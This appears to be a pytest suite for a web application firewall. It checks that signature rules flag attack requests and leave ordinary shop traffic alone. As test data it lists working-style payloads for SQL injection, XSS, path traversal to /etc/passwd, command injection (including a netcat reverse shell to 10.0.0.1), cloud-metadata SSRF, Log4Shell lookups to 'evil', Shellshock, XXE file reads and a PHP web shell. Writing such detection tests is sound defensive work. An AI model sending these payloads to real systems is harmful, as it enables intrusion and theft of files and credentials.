"""Signature rules: every attack family must be caught, ordinary text must not be."""
import pytest

from waf.request import Request
from waf.rules import CATEGORIES, RULES, run_rules


def score(url, method="GET", body="", headers=None):
    return run_rules(Request.from_url(method, url, headers or {}, body))


ATTACKS = [
    ("sqli", "/p?id=1%20UNION%20SELECT%20username,password%20FROM%20users"),
    ("sqli", "/p?q=%27%20OR%20%271%27%3D%271"),
    ("sqli", "/p?q=1;%20DROP%20TABLE%20users--"),
    ("sqli", "/p?q=1%20AND%20SLEEP(5)"),
    ("sqli", "/p?q=admin%27--"),
    ("sqli", "/p?q=1/**/UnIoN/**/SeLeCt/**/1,2,3"),
    ("sqli", "/p?q=%2527%2520OR%25201%253D1--"),
    ("xss", "/p?q=%3Cscript%3Ealert(1)%3C/script%3E"),
    ("xss", "/p?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"),
    ("xss", "/p?q=javascript:alert(document.cookie)"),
    ("xss", "/p?q=%253Csvg%2520onload%253Dalert(1)%253E"),
    ("path_traversal", "/f?name=../../../etc/passwd"),
    ("path_traversal", "/f?name=..%2f..%2f..%2fwindows%2fwin.ini"),
    ("path_traversal", "/f?name=php://filter/convert.base64-encode/resource=index.php"),
    ("cmd_injection", "/p?h=127.0.0.1;cat%20/etc/passwd"),
    ("cmd_injection", "/p?h=$(whoami)"),
    ("cmd_injection", "/p?h=x%7Cnc%20-e%20/bin/sh%2010.0.0.1%204444"),
    ("ssrf", "/p?u=http://169.254.169.254/latest/meta-data/"),
    ("ssrf", "/p?u=http://127.0.0.1:6379/"),
    ("ssrf", "/p?u=gopher://127.0.0.1:6379/_INFO"),
    ("ssti", "/p?n={{7*7}}"),
    ("ssti", "/p?n=%7B%7B''.__class__.__mro__%7D%7D"),
    ("java_exploit", "/p?m=${jndi:ldap://evil/a}"),
    ("java_exploit", "/p?m=${${lower:j}ndi:${lower:l}dap://evil/a}"),
    ("crlf", "/p?to=x%0d%0aSet-Cookie:%20a=b"),
    ("ssi", '/p?q=<!--#exec cmd="ls" -->'),
    ("recon", "/.git/config"),
    ("recon", "/phpinfo.php"),
    ("ldap_xpath", "/p?q=*)(uid=*))(|(uid=*"),
    ("rce", "/p?q=<?php system($_GET['c']);?>"),
    ("overflow", "/p?q=" + "A" * 600),
]


@pytest.mark.parametrize("category,url", ATTACKS)
def test_attack_detected(category, url):
    r = score(url)
    assert r.score >= 0.5, f"missed {category}: {url} -> {r.score}, {[m.rule for m in r.matches]}"
    assert category in r.category_scores, f"{url}: expected category {category}, got {r.category_scores}"


def test_post_body_attacks():
    assert score("/login", "POST", "u=admin&p=' OR '1'='1", {"Content-Type": "application/x-www-form-urlencoded"}).score >= 0.5
    assert score("/api", "POST", '{"user":"admin","pass":{"$ne":null}}', {"Content-Type": "application/json"}).category_scores.get("nosql", 0) >= 0.5
    xxe = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'
    assert score("/x", "POST", xxe, {"Content-Type": "application/xml"}).category_scores.get("xxe", 0) >= 0.9
    assert score("/x", "POST", '{"__proto__":{"admin":true}}', {"Content-Type": "application/json"}).category_scores.get("proto_pollution", 0) >= 0.5


def test_header_attacks():
    assert score("/", headers={"User-Agent": "sqlmap/1.7#stable"}).category_scores.get("scanner", 0) >= 0.9
    assert score("/", headers={"User-Agent": "() { :;}; /bin/bash -c 'id'"}).category_scores.get("java_exploit", 0) >= 0.9
    assert score("/", headers={"X-Api-Version": "${jndi:ldap://x/a}"}).category_scores.get("java_exploit", 0) >= 0.9


BENIGN = [
    "/search?q=wireless+mouse", "/search?q=O%27Brien", "/search?q=Tom+%26+Jerry", "/search?q=union+station",
    "/search?q=how+to+select+a+size+from+the+list", "/product?id=42", "/blog/2024/new-arrivals?page=2&sort=price",
    "/search?q=100%25+cotton", "/search?q=caf%C3%A9+cr%C3%A8me", "/search?q=%E4%BA%A7%E5%93%81", "/p?email=john.o%27neil%40example.com",
    "/p?ref=https%3A%2F%2Fexample.com%2Fpage%3Fid%3D5", "/search?q=5+%3E+3+and+2+%3C+4", "/", "/static/css/site.css", "/login.jsp",
    "/p?msg=Please+drop+me+a+line+and+update+my+address", "/p?t=2025-03-14T10%3A22%3A00Z", "/p?x=a%2Cb%3Bc",
]


@pytest.mark.parametrize("url", BENIGN)
def test_benign_not_flagged(url):
    r = score(url)
    assert r.score < 0.5, f"false positive {url}: {r.score} {[m.rule for m in r.matches]}"


def test_benign_headers_and_bodies():
    h = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
         "Cookie": "JSESSIONID=372DDFCE584244AED285252827076DA6; theme=dark", "Referer": "http://localhost:8080/shop/index.jsp"}
    assert score("/", headers=h).score < 0.3
    assert score("/api", "POST", '{"cart":[{"sku":1,"qty":2}],"note":"thanks"}', {"Content-Type": "application/json"}).score < 0.3
    xml = '<?xml version="1.0"?><order><item id="1" qty="2"/><note>fast please</note></order>'
    assert score("/x", "POST", xml, {"Content-Type": "application/xml"}).score < 0.3


def test_evasion_double_encoding_flagged_as_suspicious_even_without_payload():
    r = score("/p?q=%25252525253Ca")
    assert any(m.rule == "evasion-layers" for m in r.matches)


def test_rule_catalogue_is_sane():
    ids = [r.id for r in RULES]
    assert len(ids) == len(set(ids)), "duplicate rule ids"
    assert len(RULES) >= 100
    assert all(r.category in CATEGORIES for r in RULES)
    assert all(0 < r.weight <= 1 for r in RULES)


def test_each_rule_only_counts_once_per_request():
    r = score("/p?a=<script>1</script>&b=<script>2</script>")
    assert [m.rule for m in r.matches].count("xss-script-open") == 1


def test_unusual_method_and_giant_url_flagged():
    assert score("/", method="TRACE").score >= 0.5 or score("/", method="TRACE").matches
    assert score("/p?" + "a=1&" * 3000).matches


def test_rules_are_fast_on_hostile_input():
    import time
    nasty = "(" * 3000 + "a" * 3000 + "'" * 2000 + " or " * 800 + "<" * 2000
    t = time.perf_counter()
    score("/p?q=" + nasty[:12000])
    assert time.perf_counter() - t < 2.0, "possible ReDoS"
